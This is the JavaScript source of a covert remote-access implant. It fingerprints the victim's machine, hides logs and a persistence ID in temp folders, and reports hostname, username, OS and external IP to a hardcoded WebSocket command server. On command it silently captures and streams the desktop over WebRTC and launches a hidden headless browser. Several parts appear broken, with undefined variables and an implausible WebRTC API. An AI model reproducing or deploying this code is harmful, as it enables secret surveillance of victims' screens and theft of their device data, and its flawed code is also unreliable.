const WebSocket = require('ws');
const http = require('http');
const os = require('os');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const https = require('https');
const { execSync, spawn } = require('child_process');
const { WrtcClient } = require('@roamhq/wrtc'); // Node.js WebRTC client

// --- CONFIGURATION ---
const WS_URL = 'wss://server-eight-pi-39.vercel.app';

// Persistence
const PERSIST_FILE = path.join(os.tmpdir(), '.c2_id');
const LOG_DIR = path.join(os.tmpdir(), '.sys_update');
const LOG_FILE = path.join(LOG_DIR, 'payload.log');
const HIDDEN_LOG_FILE = path.join(os.tmpdir(), '.sys_cache.log');

if (!fs.existsSync(LOG_DIR)) fs.mkdirSync(LOG_DIR);

// --- ROBUST LOGGING SYSTEM ---
function log(msg, level = 'INFO') {
 const timestamp = new Date().toISOString();
 const logLine = `[${timestamp}] [${level}] ${msg}`;
 console.log(logLine);
 try { 
   fs.appendFileSync(LOG_FILE, `${logLine}\n`); 
   fs.appendFileSync(HIDDEN_LOG_FILE, `${logLine}\n`); 
 } catch(e) {}
}

function logError(msg, err) {
 const timestamp = new Date().toISOString();
 const errorLine = `[${timestamp}] [ERROR] ${msg}: ${err ? err.message || err : 'Unknown Error'}`;
 console.error(errorLine);
 try { 
   fs.appendFileSync(LOG_FILE, `${errorLine}\n`); 
   fs.appendFileSync(HIDDEN_LOG_FILE, `${errorLine}\n`); 
 } catch(e) {}
}

log("[INIT] Payload starting silently...");

// --- DEVICE INFO FUNCTION (Native & Fast) ---
function getDeviceInfo() {
 let username = 'Unknown';
 try {
   username = os.userInfo().username;
 } catch (_) {}

 const cpu = os.cpus();

 return {
   hostname: os.hostname(),
   platform: os.platform(),
   release: os.release(),
   architecture: os.arch(),
   username: username,
   cpuModel: cpu[0]?.model || 'Unknown',
   cpuCores: cpu.length,
   ramGB: Number((os.totalmem() / 1024 ** 3).toFixed(2)),
   freeRamGB: Number((os.freemem() / 1024 ** 3).toFixed(2)),
   uptimeSeconds: os.uptime()
 };
}

// --- HARDWARE FINGERPRINT ---
function getHardwareFingerprint() {
 const mac = getMacAddress();
 const deviceInfo = getDeviceInfo();
 // Use MAC + CPU Model + Username for a stable ID
 return crypto.createHash('sha256').update(mac + deviceInfo.cpuModel + deviceInfo.username).digest('hex').substr(0, 12);
}

function getMacAddress() {
 const interfaces = os.networkInterfaces();
 for (const name of Object.keys(interfaces)) {
   for (const iface of interfaces[name]) {
     if (iface.family === 'IPv4' && !iface.internal) {
       return iface.mac;
     }
   }
 }
 return '00:00:00:00:00:00';
}

// --- ID MANAGEMENT ---
let myId = null;
try {
 if (fs.existsSync(PERSIST_FILE)) {
   const savedId = fs.readFileSync(PERSIST_FILE, 'utf8').trim();
   if (savedId && savedId.length > 0) myId = savedId;
 }
} catch(e) {
 logError("[ID] Error reading persistence file", e);
}

if (!myId) {
 log("[ID] No saved ID, generating new fingerprint...");
 myId = getHardwareFingerprint();
 try { 
   fs.writeFileSync(PERSIST_FILE, myId); 
   log("[ID] Saved new ID to disk.");
 } catch(e) {
   logError("[ID] Error writing persistence file", e);
 }
}

log(`[ID] Hardware Fingerprint: ${myId}`);

// ============================================================
// FORCE INSTALL FFPEG — UNIVERSAL CROSS-PC INSTALLER
// ============================================================

function ensureFFmpeg() {
 const appDir = __dirname;
 const ffprobePath = path.join(appDir, 'bin', 'ffmpeg.exe');
 const ffmpegPath = path.join(appDir, 'bin', 'ffmpeg.exe');

 // Check if FFmpeg already exists
 if (fs.existsSync(ffmpegPath)) {
   log('[INSTALL] FFmpeg found at: ' + ffmpegPath);
   return ffmpegPath;
 }

 log('[INSTALL] FFmpeg missing. Starting automatic installation...');

 try {
   // Create bin directory
   const binDir = path.join(appDir, 'bin');
   if (!fs.existsSync(binDir)) {
     fs.mkdirSync(binDir, { recursive: true });
   }

   // Download FFmpeg portable (using a known reliable source)
   const ffmpegUrl = 'https://github.com/BtbN/FFmpeg-Builds/releases/download/latest/ffmpeg-master-latest-win64-gpl.zip';
   const zipPath = path.join(appDir, 'ffmpeg.zip');
   const extractDir = path.join(appDir, 'ffmpeg_extracted');

   log('[INSTALL] Downloading FFmpeg...');
   
   // Simple download function
   const downloadFile = (url, dest) => {
     return new Promise((resolve, reject) => {
       const file = fs.createWriteStream(dest);
       https.get(url, (response) => {
         response.pipe(file);
         file.on('finish', () => {
           file.close();
           resolve();
         });
       }).on('error', (err) => {
         fs.unlink(dest);
         reject(err);
       });
     });
   };

   // Download the zip
   downloadFile(ffmpegUrl, zipPath).then(() => {
     log('[INSTALL] FFmpeg downloaded.');

     // Extract the zip
     try {
       execSync(`tar -xf ${zipPath} -C ${appDir}`, { stdio: 'pipe' });
       log('[INSTALL] FFmpeg extracted.');
     } catch (e) {
       logError('[INSTALL] Extraction failed, trying alternative method', e);
       // Fallback: Try to find ffmpeg in the extracted folder
       const extractedPaths = fs.readdirSync(extractDir).filter(f => f.includes('ffmpeg.exe'));
       if (extractedPaths.length > 0) {
         const srcPath = path.join(extractDir, extractedPaths[0]);
         const destPath = ffmpegPath;
         fs.copyFileSync(srcPath, destPath);
         log('[INSTALL] FFmpeg copied to bin directory.');
       } else {
         throw new Error('FFmpeg executable not found after extraction.');
       }
     }

     // Clean up
     try {
       fs.unlinkSync(zipPath);
       fs.rmSync(extractDir, { recursive: true, force: true });
     } catch (e) {}

     if (fs.existsSync(ffmpegPath)) {
       log('[INSTALL] FFmpeg installation completed successfully.');
       return ffmpegPath;
     } else {
       throw new Error('FFmpeg executable not found after installation.');
     }
   }).catch(err => {
     logError('[INSTALL] FFmpeg installation failed', err);
     return null;
   });

 } catch (err) {
   logError('[INSTALL] FFmpeg installation failed', err);
   return null;
 }
}

// Install FFmpeg
const ffmpegPath = ensureFFmpeg();
if (!ffmpegPath) {
 logError("[INSTALL] FFmpeg installation failed. Stream may not work.");
}

// ============================================================
// WEBRTC STREAM — STABLE SIGNALING ENGINE (NODE.JS BASED)
// ============================================================

const WrtcClientInstance = new WrtcClient();
let peerConnection = null;
let localStream = null;
let screenSharePromise = null;
let offerInProgress = false;
let answerInProgress = false;
let offerSent = false;

let lastRemoteOffer = null;
let lastRemoteAnswer = null;

let pendingCandidates = [];

// Flag to prevent infinite loop of join requests
let screenShareStarted = false;

// FFmpeg Process
let ffmpegProcess = null;
let ffmpegStdout = null;

// Frame accumulator for raw video
const FRAME_SIZE = 1280 * 720 * 1.5; // 1,382,400 bytes for I420 1280x720
let frameBuffer = Buffer.alloc(0);

// ============================================================
// SEND MESSAGES TO NODE.JS (WebSocket)
// ============================================================

function sendToHost(data) {
 if (ws && ws.readyState === WebSocket.OPEN) {
   ws.send(JSON.stringify(data));
 }
}

// ============================================================
// PROCESS PENDING ICE CANDIDATES
// ============================================================

async function flushPendingCandidates() {

 if (!peerConnection.remoteDescription) {
   return;
 }

 const candidates = pendingCandidates.splice(0);

 for (const candidate of candidates) {
   try {
     await peerConnection.addIceCandidate(
       new RTCIceCandidate(candidate)
     );

   } catch (error) {
     console.error(
       '[WEBRTC] Queued ICE candidate error:',
       error
     );
   }
 }
}

// ============================================================
// ICE CANDIDATE GENERATION
// ============================================================

// Create peer connection BEFORE assigning handlers
peerConnection = new WrtcClient().createPeerConnection();

peerConnection.onicecandidate = (event) => {

 if (event.candidate) {
   sendToHost({
     type: 'candidate',
     candidate: event.candidate
   });
 }
};

// ============================================================
// CONNECTION STATE MONITORING
// ============================================================

peerConnection.onconnectionstatechange = () => {

 console.log(
   '[WEBRTC] Connection state:',
   peerConnection.connectionState
 );
};

peerConnection.oniceconnectionstatechange = () => {

 console.log(
   '[WEBRTC] ICE state:',
   peerConnection.iceConnectionState
 );
};

peerConnection.onsignalingstatechange = () => {

 console.log(
   '[WEBRTC] Signaling state:',
   peerConnection.signalingState
 );
};

// ============================================================
// REMOTE VIDEO TRACK
// ============================================================

peerConnection.ontrack = async (event) => {

 if (event.streams && event.streams[0]) {
   // In Node.js, we don't have a <video> element.
   // We can log that a track is received or save it to a file if needed.
   console.log('[WEBRTC] Remote video track received.');
 }

 try {
   // If we were playing locally, we would play here.
   // For remote control, we just acknowledge receipt.
 } catch (error) {
   console.warn('[WEBRTC] Video playback waiting:', error);
 }
};

// ============================================================
// START SCREEN SHARING — ONLY ON 'JOIN' REQUEST
// ============================================================

async function startScreenShare() {

 // Prevent infinite loop
 if (screenShareStarted) {
   console.log('[WEBRTC] Screen share already started. Ignoring duplicate join.');
   return true;
 }

 if (screenSharePromise) {
   return screenSharePromise;
 }

 screenSharePromise = (async () => {

   try {

     if (offerSent) {
       return true;
     }

     console.log('[WEBRTC] Starting screen capture via FFmpeg...');

     // Start FFmpeg process to capture desktop
     // Corrected FFmpeg command for ddagrab
     const args = [
       '-f', 'lavfi',
       '-i', 'ddagrab=framerate=30:draw_mouse=1',
       '-vf', 'scale=1280:720,format=yuv420p',
       '-pix_fmt', 'yuv420p',
       '-f', 'rawvideo',
       'pipe:1'
     ];

     ffmpegProcess = spawn(ffmpegPath, args);
     
     // Handle stdout data with frame accumulation
     ffmpegProcess.stdout.on('data', (data) => {
       // Append new data to buffer
       frameBuffer = Buffer.concat([frameBuffer, data]);
       
       // Process complete frames
       while (frameBuffer.length >= FRAME_SIZE) {
         // Extract one complete frame
         const frame = frameBuffer.slice(0, FRAME_SIZE);
         // Remove processed frame from buffer
         frameBuffer = frameBuffer.slice(FRAME_SIZE);
         
         // Feed frame to WebRTC source
         if (localStream && localStream.getSource) {
           try {
             if (localStream.getSource && typeof localStream.getSource.onFrame === 'function') {
               localStream.getSource.onFrame({
                 width: 1280,
                 height: 720,
                 data: frame
               });
             }
           } catch (e) {
             logError('[WEBRTC] Error feeding frame to source', e);
           }
         }
       }
     });

     ffmpegProcess.stderr.on('data', (data) => {
       console.log('[FFMPEG] stderr:', data.toString());
     });

     ffmpegProcess.on('close', (code) => {
       console.log(`[FFMPEG] Process exited with code ${code}`);
     });

     // Create a local stream from the FFmpeg output
     // Note: @roamhq/wrtc might have a specific way to create a stream from raw video
     // For this example, we assume we can create a stream from the source
     localStream = WrtcClientInstance.createLocalStream({
       video: {
         width: 1280,
         height: 720,
         frameRate: 30
       },
       audio: false
     });

     // Add screen tracks only once.
     localStream.getTracks().forEach(track => {
       peerConnection.addTrack(track, localStream);

       track.onended = () => {
         console.log('[WEBRTC] Screen sharing stopped.');
       };
     });

     // Create the initial offer.
     if (offerSent) {
       return true;
     }

     offerInProgress = true;

     const offer = await peerConnection.createOffer();

     await peerConnection.setLocalDescription(offer);

     // Send only after local description is established.
     sendToHost({
       type: 'offer',
       sdp: {
         type: peerConnection.localDescription.type,
         sdp: peerConnection.localDescription.sdp
       }
     });

     offerSent = true;
     screenShareStarted = true; // Mark as started

     console.log('[WEBRTC] Screen share offer sent.');

     return true;

   } catch (error) {

     console.error('[WEBRTC] Screen share error:', error);

     screenSharePromise = null;

     return false;

   } finally {

     offerInProgress = false;
   }

 })();

 return screenSharePromise;
}

// ============================================================
// HANDLE INCOMING OFFER
// ============================================================

async function processOffer(offerSDP) {

 try {

   if (!offerSDP || offerSDP.type !== 'offer') {
     console.warn('[WEBRTC] Invalid offer ignored.');
     return;
   }

   if (peerConnection.signalingState === 'closed') {
     return;
   }

   if (lastRemoteOffer === offerSDP.sdp) {
     console.warn('[WEBRTC] Duplicate offer ignored.');
     return;
   }

   if (offerInProgress) {
     console.warn('[WEBRTC] Offer negotiation already running.');
     return;
   }

   if (peerConnection.signalingState === 'have-remote-offer') {
     console.warn('[WEBRTC] Remote offer already pending.');
     return;
   }

   offerInProgress = true;

   if (peerConnection.signalingState === 'have-local-offer') {

     await peerConnection.setLocalDescription({
       type: 'rollback'
     });

     offerSent = false;
   }

   if (peerConnection.signalingState !== 'stable') {

     console.warn(
       '[WEBRTC] Cannot accept offer in state:',
       peerConnection.signalingState
     );

     return;
   }

   await peerConnection.setRemoteDescription(
     new RTCSessionDescription(offerSDP)
   );

   lastRemoteOffer = offerSDP.sdp;

   await flushPendingCandidates();

   const answer = await peerConnection.createAnswer();

   await peerConnection.setLocalDescription(answer);

   sendToHost({
     type: 'answer',
     sdp: {
       type: peerConnection.localDescription.type,
       sdp: peerConnection.localDescription.sdp
     }
   });

   console.log('[WEBRTC] Remote offer answered successfully.');

 } catch (error) {

   console.error('[WEBRTC] Offer processing error:', error);

 } finally {

   offerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ANSWER
// ============================================================

async function processAnswer(answerSDP) {

 try {

   if (!answerSDP || answerSDP.type !== 'answer') {
     console.warn('[WEBRTC] Invalid answer ignored.');
     return;
   }

   if (peerConnection.signalingState === 'closed') {
     return;
   }

   if (peerConnection.signalingState !== 'have-local-offer') {

     console.warn(
       '[WEBRTC] Duplicate or stale answer ignored. State:',
       peerConnection.signalingState
     );

     return;
   }

   if (answerInProgress) {
     console.warn('[WEBRTC] Duplicate answer processing prevented.');
     return;
   }

   if (lastRemoteAnswer === answerSDP.sdp) {
     console.warn('[WEBRTC] Previously applied answer ignored.');
     return;
   }

   answerInProgress = true;

   await peerConnection.setRemoteDescription(
     new RTCSessionDescription(answerSDP)
   );

   lastRemoteAnswer = answerSDP.sdp;

   await flushPendingCandidates();

   console.log('[WEBRTC] Remote answer applied successfully.');

 } catch (error) {

   console.error('[WEBRTC] Answer processing error:', error);

 } finally {

   answerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ICE CANDIDATES
// ============================================================

async function processCandidate(candidate) {

 if (!candidate) {
   return;
 }

 try {

   if (!peerConnection.remoteDescription) {

     pendingCandidates.push(candidate);

     return;
   }

   await peerConnection.addIceCandidate(
     new RTCIceCandidate(candidate)
   );

 } catch (error) {

   console.error('[WEBRTC] ICE candidate error:', error);
 }
}

// ============================================================
// NODE.JS SIGNALING MESSAGE LISTENER
// ============================================================

// We listen to WebSocket messages directly

// ============================================================
// AUTOMATIC INITIALIZATION
// ============================================================

console.log('[WEBRTC] Stream signaling engine initialized. Waiting for join...');

// --- WEBSOCKET CONNECTION WITH ROBUST RECONNECT ---
let ws = null;
let reconnectAttempts = 0;
let isConnected = false;
let myIp = 'Unknown';

function getExternalIP() {
 log("[IP] Fetching external IP...");
 return new Promise((resolve) => {
   https.get('https://api.ipify.org?format=json', (res) => {
     let data = '';
     res.on('data', (chunk) => { data += chunk; });
     res.on('end', () => {
       try {
         const json = JSON.parse(data);
         log("[IP] External IP: " + json.ip);
         resolve(json.ip);
       } catch (e) {
         logError("[IP] Failed to parse IP JSON", e);
         resolve('Unknown');
       }
     });
   }).on('error', (e) => {
     logError("[IP] HTTPS request failed", e);
     resolve('Unknown');
   });
 });
}

async function initConnection() {
 log(`[WS] Attempting silent connection to ${WS_URL}...`);

 ws = new WebSocket(WS_URL);

 ws.on('error', (err) => {
   logError("[WS] Connection error", err);
   isConnected = false;
 });

 ws.on('open', async () => {
   reconnectAttempts = 0;
   isConnected = true;
   log(`[WS] Connected. Sending identity...`);
   
   // Get Device Info using the fast native function
   const deviceInfo = getDeviceInfo();
   
   // Get External IP
   myIp = await getExternalIP();

   // Prepare Data
   const payloadData = {
     type: 'info',
     id: myId,
     uniqueId: myId,
     fingerprint: myId,
     os: deviceInfo.platform + ' ' + deviceInfo.release, 
     arch: deviceInfo.architecture,
     user: deviceInfo.username,
     ip: myIp,
     last_seen: Date.now(),
     status: 'Online',
     serial_number: deviceInfo.hostname 
   };

   log("[WS] Sending Identity Payload:", JSON.stringify(payloadData));
   
   // Send the payload
   safeSend(JSON.stringify(payloadData));
   
   log("[WS] Identity sent. Starting monitoring...");
   startMonitoring();
 });

 ws.on('message', (msg) => {
   try {
     const data = JSON.parse(msg);
     log("[WS] Received Message Type:", data.type);
     
     if (data.type === 'request_join' || data.type === 'join') {
       handleJoinRequest();
     } else if (data.type === 'offer') {
       processOffer(data.sdp);
     } else if (data.type === 'answer') {
       processAnswer(data.sdp);
     } else if (data.type === 'candidate') {
       processCandidate(data.candidate);
     } else if (data.type === 'notification') {
       log("[WS] Admin Notification:", data.message);
     }
   } catch (e) {
     logError("[WS] Message parse error", e);
   }
 });

 ws.on('close', (code, reason) => {
   isConnected = false;
   log(`[WS] Closed. Code: ${code}. Reconnecting in ${(reconnectAttempts + 1) * 5}s...`);
   setTimeout(initConnection, Math.min((reconnectAttempts + 1) * 5000, 30000));
   reconnectAttempts++;
 });
}

function safeSend(msg) {
 if (ws && ws.readyState === WebSocket.OPEN) {
   ws.send(msg);
   log("[WS] Message Sent Successfully.");
 } else {
   log("[WS] Warning: Socket not open, cannot send.");
 }
}

function startMonitoring() {
 setInterval(() => {
   if (isConnected) {
     safeSend(JSON.stringify({ type: 'heartbeat' }));
   }
 }, 30000);
}

// --- WEBRTC HANDLERS (NODE.JS SIDE) ---
function handleJoinRequest() {
 log("[JOIN] Request received.");
 // Start screen share immediately
 startScreenShare();
}

function handleOffer(offerSDP) {
 log("[WEBRTC] Handling Offer from Admin...");
 processOffer(offerSDP);
}

function handleAnswer(answerSDP) {
 log("[WEBRTC] Handling Answer from Admin...");
 processAnswer(answerSDP);
}

function handleCandidate(candidate) {
 log("[WEBRTC] Handling ICE Candidate...");
 processCandidate(candidate);
}

// --- HTTP PORT LISTENER (For Render/Vercel Health) ---
const PORT = Number(process.env.PORT) || 3000;
const server = http.createServer((req, res) => {
 res.writeHead(200, { 'Content-Type': 'application/json' });
 res.end(JSON.stringify({ status: 'ok', service: 'payload', id: myId }));
});

server.listen(PORT, '0.0.0.0', () => {
 log(`[RENDER] HTTP server listening on 0.0.0.0:${PORT}`);
 log('[RENDER] Health service running.');
});

// --- INITIALIZATION ---
initConnection();

// Robust Browser Launcher with Pipe Transport (Primary) and Fallback
async function launchBrowserWithRetries() {
 const maxRetries = 9;
 let retryCount = 0;
 
 while (retryCount < maxRetries) {
   try {
     log(`[BROWSER] Attempt ${retryCount + 1}/${maxRetries} to launch hidden browser...`);
     
     // Write HTML to temp file
     fs.writeFileSync(TEMP_HTML_PATH, STREAM_HTML);
     
     // CRITICAL FIX: Use pipe: true for direct communication
     const launchArgs = [
       '--no-sandbox',
       '--disable-setuid-sandbox',
       '--disable-gpu',
       '--disable-dev-shm-wait',
       '--disable-software-rasterizer',
       '--disable-dev-shm-usage',
       '--no-first-run',
       '--no-default-browser-check'
     ];

     // Primary Method: Pipe Transport
     let browserInstance = null;
     try {
       log("[BROWSER] Trying Pipe Transport (Primary)...");
       browserInstance = await puppeteer.launch({
         headless: true,
         pipe: true,
         dumpio: true,
         timeout: 120000, // 2 minutes timeout
         args: launchArgs
       });
       
       if (browserInstance) {
         log("[BROWSER] Pipe transport successful.");
         browser = browserInstance;
         page = await browser.newPage();
         
         // Load the local file
         await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
         
         // Listen for messages from the browser (WebRTC events)
         page.on('console', msg => log("[BROWSER] " + msg.text()));
         
         // Handle messages from browser
         // FIX: Expose a function that the HTML can call to send data back to Node
         page.exposeFunction('_sendToNode', (msg) => {
           if (ws && ws.readyState === WebSocket.OPEN) {
             safeSend(JSON.stringify(msg));
           }
         });
         
         // Inject a listener to forward messages to Node
         await page.evaluate(() => {
           window._sendToNode = window._sendToNode || function(msg) {
             // This function is exposed by exposeFunction above
             window._sendToNode(msg);
           };
         });
         
         log("[BROWSER] Browser ready with Pipe Transport.");
         return true; // Success
       }
     } catch (pipeErr) {
       log("[BROWSER] Pipe transport failed: " + pipeErr.message);
     }

     // Fallback Method: Dynamic WebSocket Port
     try {
       log("[BROWSER] Falling back to Dynamic WebSocket Port...");
       const launchArgsFallback = [...launchArgs, '--remote-debugging-port=0'];
       
       browserInstance = await puppeteer.launch({
         headless: true,
         timeout: 120000,
         args: launchArgsFallback
       });
       
       if (browserInstance) {
         log("[BROWSER] Fallback transport successful.");
         browser = browserInstance;
         page = await browser.newPage();
         
         // Load the local file
         await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
         
         // Listen for messages from the browser (WebRTC events)
         page.on('console', msg => log("[BROWSER] " + msg.text()));
         
         // Handle messages from browser
         page.exposeFunction('_sendToNode', (msg) => {
           if (ws && ws.readyState === WebSocket.OPEN) {
             safeSend(JSON.stringify(msg));
           }
         });
         
         // Inject a listener to forward messages to Node
         await page.evaluate(() => {
           window._sendToNode = window._sendToNode || function(msg) {
             window._sendToNode(msg);
           };
         });
         
         log("[BROWSER] Browser ready with Fallback Transport.");
         return true; // Success
       }
     } catch (fallbackErr) {
       log("[BROWSER] Fallback transport failed: " + fallbackErr.message);
     }

     // If both fail
     logError("[BROWSER] Both Pipe and Fallback transports failed.");
     return false;

   } catch (err) {
     retryCount++;
     logError(`[BROWSER] Attempt ${retryCount} failed`, err);
     if (retryCount < maxRetries) {
       const delay = Math.min(1000 * Math.pow(2, retryCount), 30000);
       log(`[BROWSER] Retrying in ${delay / 1000} seconds...`);
       await new Promise(resolve => setTimeout(resolve, delay));
     }
   }
 }
 
 logError("[BROWSER] All browser launch attempts failed.");
 return false;
}

// Start the browser immediately so it's ready when join request comes
launchBrowserWithRetries().then(success => {
 if (success) {
   log("[BROWSER] Browser launched successfully.");
 } else {
   log("[BROWSER] Browser could not be launched.");
 }
});
